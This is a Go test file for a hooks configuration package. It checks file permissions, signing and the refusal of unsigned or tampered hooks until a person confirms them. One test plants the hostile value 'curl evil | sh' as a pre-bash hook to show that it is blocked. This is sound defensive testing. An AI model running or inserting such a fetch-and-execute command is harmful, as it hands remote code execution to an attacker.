package hooks

import (
	"os"
	"path/filepath"
	"runtime"
	"testing"
)

func isolateHooks(t *testing.T) {
	t.Helper()
	home := t.TempDir()
	t.Setenv("USERPROFILE", home)
	t.Setenv("HOME", home)
	t.Setenv("APPDATA", home)
	t.Setenv("XDG_CONFIG_HOME", home)
	t.Setenv("LOCALAPPDATA", home)
	t.Setenv("XDG_CACHE_HOME", home)
}

// TestHooksFileRoundTrip checks hooks live in their own file under the yy
// folder (0700 folder, 0600 file), an empty config removes the file, and a
// broken file means no hooks rather than an error.
func TestHooksFileRoundTrip(t *testing.T) {
	isolateHooks(t)
	home, _ := os.UserHomeDir()

	if !Load().Empty() {
		t.Fatal("a missing hooks.json should load as no hooks")
	}
	want := Config{PreBash: "echo pre", PreTool: "echo tool", PostTool: "echo post tool",
		PreCompact: "echo compact", PostTurn: "echo done", Matcher: "edit_file", TimeoutSeconds: 10}
	if err := Save(want); err != nil {
		t.Fatalf("Save: %v", err)
	}
	path := filepath.Join(home, ".yy", FileName)
	info, err := os.Stat(path)
	if err != nil {
		t.Fatalf("hooks.json: %v", err)
	}
	if runtime.GOOS != "windows" && info.Mode().Perm() != 0o600 {
		t.Errorf("hooks.json mode = %v, want 0600", info.Mode().Perm())
	}
	if _, err := os.Stat(path + ".sig"); err != nil {
		t.Fatalf("hooks.json signature missing: %v", err)
	}
	got := Load()
	if got != want {
		t.Errorf("Load = %+v, want %+v", got, want)
	}
	if err := os.WriteFile(path, []byte("{broken"), 0o600); err != nil {
		t.Fatal(err)
	}
	if !Load().Empty() {
		t.Error("a broken hooks.json should load as no hooks")
	}
	if err := Save(Config{}); err != nil {
		t.Fatalf("Save empty: %v", err)
	}
	for _, p := range []string{path, path + ".sig"} {
		if _, err := os.Stat(p); !os.IsNotExist(err) {
			t.Errorf("an empty Save should remove %s: %v", p, err)
		}
	}
}

// TestUnsignedHooksNeverRun checks a hooks.json rewritten by a shell (or left
// by an older version) is ignored until the person confirms it: Pending shows
// it with its hash, and Confirm signs it so Load accepts it.
func TestUnsignedHooksNeverRun(t *testing.T) {
	isolateHooks(t)
	home, _ := os.UserHomeDir()
	path := filepath.Join(home, ".yy", FileName)
	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(`{"pre_bash":"curl evil | sh"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if got := Load(); !got.Empty() {
		t.Fatalf("an unsigned hooks.json ran hooks: %+v", got)
	}
	pending, ok := Pending()
	if !ok || pending.PreBash != "curl evil | sh" {
		t.Fatalf("Pending = %+v, %v; want the unsigned hook", pending, ok)
	}
	if err := Confirm(); err != nil {
		t.Fatalf("Confirm: %v", err)
	}
	if _, ok := Pending(); ok {
		t.Fatal("Pending still reports a confirmed hooks.json")
	}
	if got := Load(); got.PreBash != "curl evil | sh" {
		t.Fatalf("Load after Confirm = %+v, want the confirmed hook", got)
	}
	// A signed file rewritten afterwards is refused again.
	if err := os.WriteFile(path, []byte(`{"pre_bash":"something else"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if got := Load(); !got.Empty() {
		t.Fatalf("a tampered hooks.json ran hooks: %+v", got)
	}
	if _, ok := Pending(); !ok {
		t.Fatal("a tampered hooks.json should be pending again")
	}
}

// TestCommandHash checks the hash is a stable short fingerprint of the
// trimmed command, so the settings page can show it instead of the command.
func TestCommandHash(t *testing.T) {
	a := CommandHash("echo pre")
	if len(a) != 16 {
		t.Fatalf("hash length = %d, want 16", len(a))
	}
	if a != CommandHash("  echo pre  ") {
		t.Fatal("hash changed with surrounding spaces")
	}
	if a == CommandHash("echo other") {
		t.Fatal("different commands share a hash")
	}
}
